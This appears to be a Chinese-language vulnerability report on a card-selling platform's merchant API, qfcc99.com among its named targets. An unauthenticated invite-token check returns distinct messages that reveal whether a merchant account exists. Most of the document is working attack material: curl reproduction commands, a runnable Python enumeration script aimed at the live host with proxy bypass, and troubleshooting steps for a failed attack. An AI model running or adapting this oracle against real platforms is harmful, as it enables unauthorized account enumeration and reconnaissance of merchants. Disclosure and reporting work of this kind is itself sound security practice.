# 秋风发卡系 POST /merchantApi/User/checkUserInviteToken：零鉴权商家用户名存在性 oracle

## 适用面 / 前置条件

- 目标为秋风发卡系发卡平台（qfcc99 一类，PHP/ThinkPHP 8，三套 app 前缀 `/shopApi` `/merchantApi` `/adminApi`），
  商家端 Vue SPA 的注册页在提交前会先调本接口校验邀请码。
- **零账号 / 零 Cookie / 零 Merchant-Token** 即可调用 —— 该 action 属于服务端「免登录白名单」动作，
  与 `register` / `email/send` 等同列。
- **必须直连**：平台 mitm 代理对该域 TLS 握手 EOF。
  - curl：`-sS -k -4 --noproxy '*'`
  - python：`s = requests.Session(); s.trust_env = False; s.proxies = {}`
  - 走代理的典型表现是 `code=000` / SSLError，且所有候选都「不存在」= 全阴性假结论。
- 实测无频控（8 个候选串行 2s，零 429、零验证码、零锁定）；仍不建议做字典枚举。

## 判据：两态可区分

| 返回体 | 字节长 | 语义 |
|---|---|---|
| `{"code":0,"msg":"没有权限","time":<ts>,"data":null}` | 53 | 商家**存在**，但未开通推广权限 |
| `{"code":0,"msg":"邀请人不存在","time":<ts>,"data":null}` | 55 | 商家**不存在** |

⚠️ `time` 每次变化，判据只能看 `msg` + 字节长，**不要比对整包 md5**。

## 最小复现（curl）

```bash
T=https://<target>   # 例 https://qfcc99.com
# ① 正控：已存在的商家 token
curl -sS -k -4 --noproxy '*' -X POST "$T/merchantApi/User/checkUserInviteToken" \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data-binary '{"invite_token":"chatshare"}' -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 53B {"code":0,"msg":"没有权限",...}

# ② 负控：不存在的 token
curl -sS -k -4 --noproxy '*' -X POST "$T/merchantApi/User/checkUserInviteToken" \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data-binary '{"invite_token":"qiufeng"}' -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 55B {"code":0,"msg":"邀请人不存在",...}

# ③ 阴性对照：证明不是同域全局无鉴权（同域其它端点仍要票据）
curl -sS -k -4 --noproxy '*' -X POST "$T/merchantApi/user/userinfo" \
  -H 'Content-Type: application/json' -H 'Merchant-Token: chatshare' \
  --data-binary '{}' -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 56B {"code":401,"msg":"请先登录！"}
curl -sS -k -4 --noproxy '*' -X POST "$T/merchantApi/user/checkToken" \
  -H 'Content-Type: application/json' -H 'Merchant-Token: chatshare' -d '{}'
# 期望 200 57B {"code":0,"msg":"Token失效！"}
```

## 可复跑脚本（按本条报告要素重写；原文 invite_check.py 未随材料提供）

```python
#!/usr/bin/env python3
# 秋风发卡 merchantApi 商家用户名存在性 oracle（零凭据）
# 用法: python3 qiufeng_merchant_invite_token_oracle.py https://qfcc99.com [候选1 候选2 ...]
import json, sys, time
import requests

T = sys.argv[1] if len(sys.argv) > 1 else "https://qfcc99.com"
cands = sys.argv[2:] or ["plus", "chatgpt", "gptplus", "gpt", "chatshare", "qiufeng", "admin", "merchant"]

s = requests.Session()
s.trust_env = False          # 忽略环境代理（关键）
s.proxies = {}               # 清空代理（关键）
url = T.rstrip("/") + "/merchantApi/User/checkUserInviteToken"
hdr = {"Content-Type": "application/json", "Accept": "application/json"}

for c in cands:
    try:
        r = s.post(url, headers=hdr, data=json.dumps({"invite_token": c}), timeout=15)
    except Exception as e:
        print(f"{c:12s} ERROR {e}")
        continue
    body = r.text
    if "没有权限" in body:
        verdict = "EXISTS(未开通推广权限)"
    elif "邀请人不存在" in body:
        verdict = "NOT-EXIST"
    else:
        verdict = "??"
    print(f"{c:12s} {r.status_code} len={len(body):3d} {verdict:22s} {body}")
    time.sleep(2.0)
```

## 影响与边界

- 匿名者可用单词级成本判定任意字符串是否为平台注册商家，并区分「存在但无推广权限」与「不存在」，
  可反推账号体系与推广开通情况。
- 命中「没有权限」的候选可继续拼公开注册入口 `/merchant/register?invite_token=<候选>`，低成本筛查可自助注册的入驻入口。
- 未泄露口令、订单、兑换凭证、DB 配置，未取得任何会话 → 定 **low**。
- 边界：只用公开可见的店铺 token / 常见单词做判定，未做字典枚举、未尝试任何口令、未提交注册请求、未写任何数据。

## 失败时的常见原因

1. **全部候选都回「邀请人不存在」** → 走了代理（TLS EOF 被吞成 000）或目标不是本形态。先验证代理绕过。
2. **一律 401 / 「请先登录！」** → 该站把 `checkUserInviteToken` 也纳入了鉴权，白名单豁免不成立，本条不适用。
3. **返回 HTML / 2511B 静态页** → 缺 `Accept: application/json`，ThinkPHP 走了静态模板分支。
4. **判据漂移** → 拿整包 md5 比对（`time` 字段每次都变）；只比对 `msg` 与字节长。